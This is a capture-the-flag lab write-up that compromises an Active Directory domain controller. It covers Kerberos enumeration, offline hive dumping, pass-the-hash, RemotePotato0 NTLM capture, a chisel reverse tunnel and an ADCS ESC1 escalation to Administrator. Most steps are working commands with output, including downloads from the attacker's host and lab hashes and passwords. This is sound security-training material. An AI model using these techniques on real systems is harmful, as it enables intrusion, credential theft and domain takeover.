# Shibuya Writeup

## Machine Information

| Machine | Shibuya |
|---|---|
| OS | Windows Server 2022 (Build 20348) |
| Difficulty | Hard |
| Target | 10.129.234.42 (`AWSJPDC0522.shibuya.vl`) |

> [!Note]
> bloodyhell Enumeration T-T

---

## Enumeration

### Nmap and Clock Skew

Nmap showed `AWSJPDC0522`, a Windows Server 2022 Domain Controller for `shibuya.vl` with SSH, Kerberos, RPC, SMB, RDP, ADWS, and LDAP only on the TLS ports `3268`/`3269` (no plain `389`). SMB signing was required, null auth was enabled, and the DC clock was **7 hours and 1 minute behind** my machine.

```
PORT      STATE SERVICE       VERSION
22/tcp    open  ssh           OpenSSH for_Windows_9.5 (protocol 2.0)
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-24 07:15:39Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: shibuya.vl)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: shibuya.vl)
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Host: AWSJPDC0522; OS: Windows; CPE: cpe:/o:microsoft:windows
|_clock-skew: mean: -7h01m51s
| smb2-security-mode: 3.1.1: Message signing enabled and required
```

I set `domain=shibuya.vl`, `dc=AWSJPDC0522.shibuya.vl`, and `ca=shibuya-AWSJPDC0522-CA`. Null SMB authenticated, but share listing returned `STATUS_ACCESS_DENIED`, `guest` was disabled, and anonymous `rpcclient enumdomusers` was denied, so I switched to Kerberos-based user enumeration.

```bash
nxc smb $ip -u '' -p '' --shares
nxc smb $ip -u 'guest' -p '' --shares
rpcclient -N -U "" $ip   # enumdomusers -> NT_STATUS_ACCESS_DENIED
```

### Kerberos User Enumeration

`kerbrute userenum` against the KDC returned `purple@shibuya.vl` and `red@shibuya.vl` (plus case variants). A username-as-password check over NTLM failed, and over Kerberos it hit `KRB_AP_ERR_SKEW` running it under `faketime -f "-7h"` aligned my clock with the DC and both accounts validated. Uppercase variants failed pre-authentication.

```bash
kerbrute userenum -d $domain /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt --dc $ip
# [+] VALID USERNAME: purple@shibuya.vl / red@shibuya.vl
faketime -f "-7h" nxc smb $ip -u user.txt -p user.txt --no-bruteforce -k
# [+] shibuya.vl\purple:purple
# [+] shibuya.vl\red:red
```

![Kerbrute valid usernames](./images/kerbrute.png)

Using `red:red` with `--rid-brute` I extracted all domain users, and `GetNPUsers.py -request` confirmed nobody was AS-REP roastable. However, `nxc smb ... -k --users` dumped the user descriptions, and `svc_autojoin` had its plaintext password `K5&A6Dw9d8jrKWhV` sitting right there in the Description field.

```bash
faketime -f "-7h" nxc smb $ip -u red -p 'red' -k --rid-brute > rid.txt
GetNPUsers.py $domain/red:'red' -request -dc-ip $ip -usersfile valid_user.txt
faketime -f "-7h" nxc smb $ip -u red -p 'red' -k --users
# svc_autojoin  ...  K5&A6Dw9d8jrKWhV
```

![svc_autojoin plaintext password in description](./images/desc.png)

`svc_autojoin` authenticated over SMB and RDP. When I tried `gpp_privileges`, NetExec found `GptTmpl.inf` over SMB but then its LDAP connection timed out the DC's LDAP service was not reachable from my side, a constraint that shaped the rest of the engagement.

```bash
nxc smb $ip -u svc_autojoin -p 'K5&A6Dw9d8jrKWhV' -k
nxc smb $ip -u svc_autojoin -p 'K5&A6Dw9d8jrKWhV' -k -M gpp_privileges
# [-] LDAP connection failed: [Errno 110] Connection timed out
```

![LDAP timeout on gpp_privileges](./images/no_ldap.png)

## Initial Foothold

### WIM Images > Offline Hive Dump

`svc_autojoin` had READ on `images$` and `users`. The `images$` share held three WIM files and `vss-meta.cab`, which looked like workstation backup images.

```bash
nxc smb $ip -u svc_autojoin -p 'K5&A6Dw9d8jrKWhV' -k --shares
smbclient //$ip/images$ -U 'svc_autojoin%K5&A6Dw9d8jrKWhV'
# AWSJPWK0222-01.wim, AWSJPWK0222-02.wim, AWSJPWK0222-03.wim, vss-meta.cab
```

![Shares readable by svc_autojoin including images$](./images/shares.png)

I extracted `AWSJPWK0222-01.wim` with `7z` and looked through `Users\simon.watson`. Its `NTUSER.DAT` did not yield anything interesting via `regipy-dump` (after injecting the missing `click` and `tabulate` dependencies into the venv), so I moved to the second WIM.

```
7z x AWSJPWK0222-01.wim
regipy-dump NTUSER.DAT > NTUSER.TXT
# no useful RecentDocs or credentials
```

The second WIM contained the system registry hives `SAM`, `SECURITY`, and `SYSTEM`. Feeding those to `secretsdump.py` gave the boot key, local SAM hashes (including `operator:1000:...:5d8c3d1a20bd63f60f469f6763ca0d50`), cached domain credentials for `SHIBUYA.VL/Simon.Watson`, and the `$MACHINE.ACC` AES keys.

```
secretsdump.py -system SYSTEM -sam SAM -security SECURITY LOCAL
[*] Target system bootKey: 0x2e971736685fc53bfd5106d471e2f00f
operator:1000:aad3b435b51404eeaad3b435b51404ee:5d8c3d1a20bd63f60f469f6763ca0d50:::
SHIBUYA.VL/Simon.Watson:$DCC2$10240#Simon.Watson#04b20c71b23baf7a3025f40b3409e325
SHIBUYA\AWSJPWK0222$:aes256-cts-hmac-sha1-96:d89eda55508b0c75014df1bc4516575d97d095683267533f343afdc285dc12b0
```

![Offline SAM/SECURITY/SYSTEM dump and Simon.Watson cached credential](./images/hash.png)

### Password Reuse > SSH as `simon.watson`

I first tried the machine account AES key against SSH and RDP as `Simon.Watson`, but RDP returned `KDC_ERR_PREAUTH_FAILED` and SSH did not accept it. The cached MSCache2 hash was not directly usable, so I tested the obvious hypothesis, `simon.watson` might have reused the local `operator` account's password. Passing `5d8c3d1a20bd63f60f469f6763ca0d50` as `Simon.Watson`'s NT hash worked over SMB.

```bash
nxc smb $ip -u Simon.Watson -H 5d8c3d1a20bd63f60f469f6763ca0d50
# [+] shibuya.vl\Simon.Watson:5d8c3d1a20bd63f60f469f6763ca0d50
```

With SMB write access to `users\simon.watson`, I generated an RSA keypair, dropped `authorized_keys` into `.ssh\`, and connected over OpenSSH for Windows as `simon.watson`. The `user.txt` on the Desktop was mine.

```bash
ssh-keygen -t rsa
smbclient.py $domain/Simon.Watson@$dc -dc-ip $ip \
  -hashes aad3b435b51404eeaad3b435b51404ee:5d8c3d1a20bd63f60f469f6763ca0d50 -target-ip $ip
# use users -> cd simon.watson -> mkdir .ssh -> cd .ssh -> put authorized_keys
ssh -i id_rsa Simon.Watson@10.129.234.42
type C:\Users\simon.watson\Desktop\user.txt
# 73531560a013b61326392eba28efc261
```

![authorized_keys placed and SSH shell as simon.watson](./images/ssh.png)
![User flag](./images/user.png)

---

## Privilege Escalation

### Finding the Active Session with RunasCs

Inside the SSH session I loaded the AD module (its actual name here was `activedirectory`, not `active-directory`), inspected `nigel.mills`, and pulled the domain SID `S-1-5-21-87560095-894484815-3652015022`. Running `qwinsta` directly in SSH returned `No session exists for *` because SSH does not create an interactive console session.

```powershell
import-module activedirectory
Get-ADUser -Identity nigel.mills
Get-ADDomain
qwinsta   # No session exists for *
```

I downloaded `RunasCs.exe` and called it with `-l 9` (`LOGON32_LOGON_NEW_CREDENTIALS`, netonly) and dummy `x x` credentials to get a token able to query session information. That revealed `nigel.mills` active in **session 1** via RDP.

```powershell
wget http://10.10.15.222:8000/RunasCs.exe -o RunasCs.exe
.\RunasCs.exe x x "qwinsta" -l 9
# rdp-tcp#0  nigel.mills  1  Active
```

![qwinsta via RunasCs -l 9 showing nigel.mills in session 1](./images/qwinsta.png)

### RemotePotato0 Cross-Session NTLM Capture

With an active RDP session owned by `nigel.mills` and a Server 2022 DC, **RemotePotato0** was the right tool, it triggers a DCOM activation inside session 1 and relays/captures the NTLM authentication of that session's user. Server 2019+ reserves port 135 for RPCSS, so RogueOxidResolver had to be reached through a redirector on my attacker box.

My first attempt forwarded to port `9999`, which Windows Firewall on the target blocked DCOM failed with `0x800706ba (The RPC server is unavailable)`. Switching both the socat target and RemotePotato0's `-p` to `8888` (a port allowed by the firewall) made the chain complete, and the RPC relay server on port `9997` captured `SHIBUYA\Nigel.Mills`'s NetNTLMv2 hash.

```bash
sudo socat -v TCP-LISTEN:135,fork,reuseaddr TCP:10.129.234.42:8888
```
```powershell
.\potato.exe -m 2 -x 10.10.15.222 -p 8888 -s 1
# [*] RPC relay server listening on port 9997 ...
# [*] Starting RogueOxidResolver RPC Server listening on port 8888 ...
# [+] Received the relayed authentication on the RPC relay server on port 9997
# [+] User hash stolen!  NTLMv2 Username : SHIBUYA\Nigel.Mills
```

Here port 135 carries only the `ResolveOxid2` "where is the object?" conversation through socat; the **NTLM authentication itself** goes from RPCSS over loopback to the RPC relay server on `9997`, so `9997` never needed a firewall rule while `8888` did.

`socat -v` showed the NTLMSSP exchange and `SHIBUYA\NIGEL.MILLS` in the traffic, and hashcat mode `5600` cracked the hash to `Sail2Boat3` in about a second, giving RDP as `nigel.mills` with `(Pwn3d!)`.

```bash
hashcat -m 5600 -a 0 hash.txt /opt/rockyou.txt
# NIGEL.MILLS::SHIBUYA:...:Sail2Boat3
nxc rdp $ip -u nigel.mills -p Sail2Boat3
# [+] shibuya.vl\nigel.mills:Sail2Boat3 (Pwn3d!)
```

![socat traffic and RemotePotato0 captured NTLMv2 hash](./images/hash_capture.png)
![Hashcat cracking Nigel.Mills NetNTLMv2](./images/cracked.png)

### ADCS ESC1 Over a Reverse Chisel SOCKS Tunnel

In the RDP session, `net user nigel.mills` and `whoami /groups` showed membership in `SHIBUYA\t1_admins`, `shibuya`, and `ssh`. `Get-ADGroup -Identity "t1_admins"` had no description, so I checked ADCS and found `http://10.129.234.42/certsrv/certfnsh.asp` via `enum_ca`.

```powershell
net user nigel.mills
whoami /groups
Get-ADGroup -Identity "t1_admins" -Properties Description | Select-Object SamAccountName, Description
```
```bash
nxc smb $ip -u nigel.mills -p Sail2Boat3 -M enum_ca
# Active Directory Certificate Services Found.
```

![nigel.mills group memberships including t1_admins](./images/group.png)

Because DC LDAP was not reachable from my machine, I uploaded `chisel.exe` to the RDP session and started a reverse SOCKS tunnel, letting Certipy reach the DC's TLS LDAP and RPC ports through `proxychains`.

```bash
chisel server -p 8000 --reverse
```
```powershell
wget http://10.10.15.222:8000/chisel.exe -o chisel.exe
.\chisel.exe client 10.10.15.222:8000 R:1080:socks
```

![Chisel binary download and reverse tunnel setup](./images/chisel.png)

`proxychains certipy find ... -vulnerable` returned the `ShibuyaWeb` template: `Enrollee Supplies Subject`, `Client Authentication`, `Any Purpose`, `Enrollment Agent`, `Requires Manager Approval: False`, **Minimum RSA Key Length: 4096**, and enrollment rights granted to `t1_admins`. That is a textbook **ESC1** (plus ESC2/ESC3/ESC17), and `nigel.mills` was in the enrollable group.

```bash
proxychains certipy find -u nigel.mills@$domain -p Sail2Boat3 -k \
  -dc-ip $ip -target-ip $ip -vulnerable -dc-host $dc
```

![ShibuyaWeb template showing ESC1 and 4096-bit minimum](./images/template.png)

I then requested a certificate for UPN `_admin` with the object SID `S-1-5-21-87560095-894484815-3652015022-500` (the built-in Administrator's RID `-500`), making sure to pass `-key-size 4096` because Certipy defaults to 2048 and the template enforces 4096. A few `-k`/ccache variants failed before this direct password-based request succeeded and produced `_admin.pfx`.

```bash
proxychains certipy req -u nigel.mills -p "$hash" -target-ip $ip \
  -ca $ca -template 'ShibuyaWeb' -upn _admin -key-size 4096 \
  -sid S-1-5-21-87560095-894484815-3652015022-500 -dc-host $dc -dc-ip $ip
# [*] Got certificate with UPN '_admin'
# [*] Certificate object SID is 'S-1-5-21-87560095-894484815-3652015022-500'
# [*] Saving certificate and private key to '_admin.pfx'
```

![Certipy ESC1 request producing _admin.pfx](./images/_admin_pfx.png)

`certipy auth -pfx _admin.pfx` performed PKINIT to get a TGT for `_admin@shibuya.vl` and returned its NT hash `bab5b2a004eabb11d865f31912b6b430`.

```bash
proxychains certipy auth -pfx _admin.pfx -dc-ip $ip -domain $domain
# [*] Got hash for '_admin@shibuya.vl': aad3b435b51404eeaad3b435b51404ee:bab5b2a004eabb11d865f31912b6b430
```

## Root

Using the recovered hash I connected with `smbclient.py` as `_admin` and read `root.txt` from `users\Administrator\Desktop`.

```bash
smbclient.py $domain/_admin@$dc -dc-ip $ip \
  -hashes aad3b435b51404eeaad3b435b51404ee:bab5b2a004eabb11d865f31912b6b430 -target-ip $ip
# use users -> cd Administrator -> cd Desktop -> cat root.txt
# 5b150cc71e974d37624299cdd83798f1
```

![Authenticated as _admin over SMB](./images/login_smb_as_admin.png)
![Root flag captured](./images/root.png)

---

## Lessons Learned

- **Clock skew is a prerequisite, not a footnote.** `faketime -f "-7h"` turned `KRB_AP_ERR_SKEW` into valid Kerberos logons for the initial foothold.
- **User descriptions are an underrated credential source.** `svc_autojoin` had its plaintext password in the Description attribute, readable by any authenticated domain user.
- **Offline backups turn into credentials.** Extracting `SAM`/`SECURITY`/`SYSTEM` from a WIM gave the local `operator` hash that `simon.watson` had reused for his domain account.
- **RunasCs `-l 9` reveals interactive sessions.** A netonly logon with dummy credentials bypassed the SSH "No session exists for *" limitation and exposed `nigel.mills` in session 1.
- **Port 135 redirector + firewall-aware port choice makes RemotePotato0 work on Server 2022.** Port `9999` was blocked by Windows Firewall (`0x800706ba`), while `8888` was allowed; the NTLM auth lands on loopback `9997`, not through socat.
- **ADCS ESC1 with `-sid -500` is a direct path to Administrator.** Combining `EnrolleeSuppliesSubject`, `t1_admins` enrollment rights, UPN `_admin`, SID `-500`, and the required `-key-size 4096` yielded a PKINIT-capable cert for the built-in Administrator.
- **A reverse SOCKS tunnel solves " LDAP is not reachable".** Chisel gave Certipy access to the DC's internal LDAP/RPC while RDP provided the execution context.

---

## Tools & References

| Tool | Purpose |
|---|---|
| nmap | Port/service discovery, clock skew and signing checks |
| kerbrute | Kerberos username enumeration |
| ntpdate, faketime | Kerberos clock synchronization and offset emulation |
| nxc | SMB/LDAP/RDP/SSH auth checks, RID brute, user enumeration, modules |
| GetNPUsers.py | AS-REP Roasting check |
| secretsdump.py | Offline SAM/SECURITY/SYSTEM hive credential dumping |
| smbclient, smbclient.py | SMB file access and `authorized_keys` placement |
| 7z, regipy-dump | WIM extraction and offline `NTUSER.DAT` inspection |
| RunasCs | Netonly session enumeration (`-l 9`) |
| socat | Port-135 > port-8888 redirector for RemotePotato0 |
| RemotePotato0 | Cross-session DCOM activation and NTLMv2 capture |
| hashcat | NetNTLMv2 cracking (mode 5600) |
| chisel | Reverse SOCKS tunnel into the internal network |
| proxychains | Routing Certipy through the SOCKS tunnel |
| certipy | ADCS ESC1 discovery, certificate request, PKINIT auth |
| Evil-WinRM | PowerShell access for AD module queries |

**References:**
- [RemotePotato0 (Antonio Coco)](https://github.com/antonioCoco/RemotePotato0)
- [RunasCs (Antonio Coco)](https://github.com/antonioCoco/RunasCs)
- [Certipy](https://github.com/ly4k/Certipy)
- [Chisel](https://github.com/jpillora/chisel)
- [ADCS ESC1 / Certificate Templates abuse (SpecterOps)](https://posts.specterops.io/certificates-and-powershell-9dd03e97f3cc)
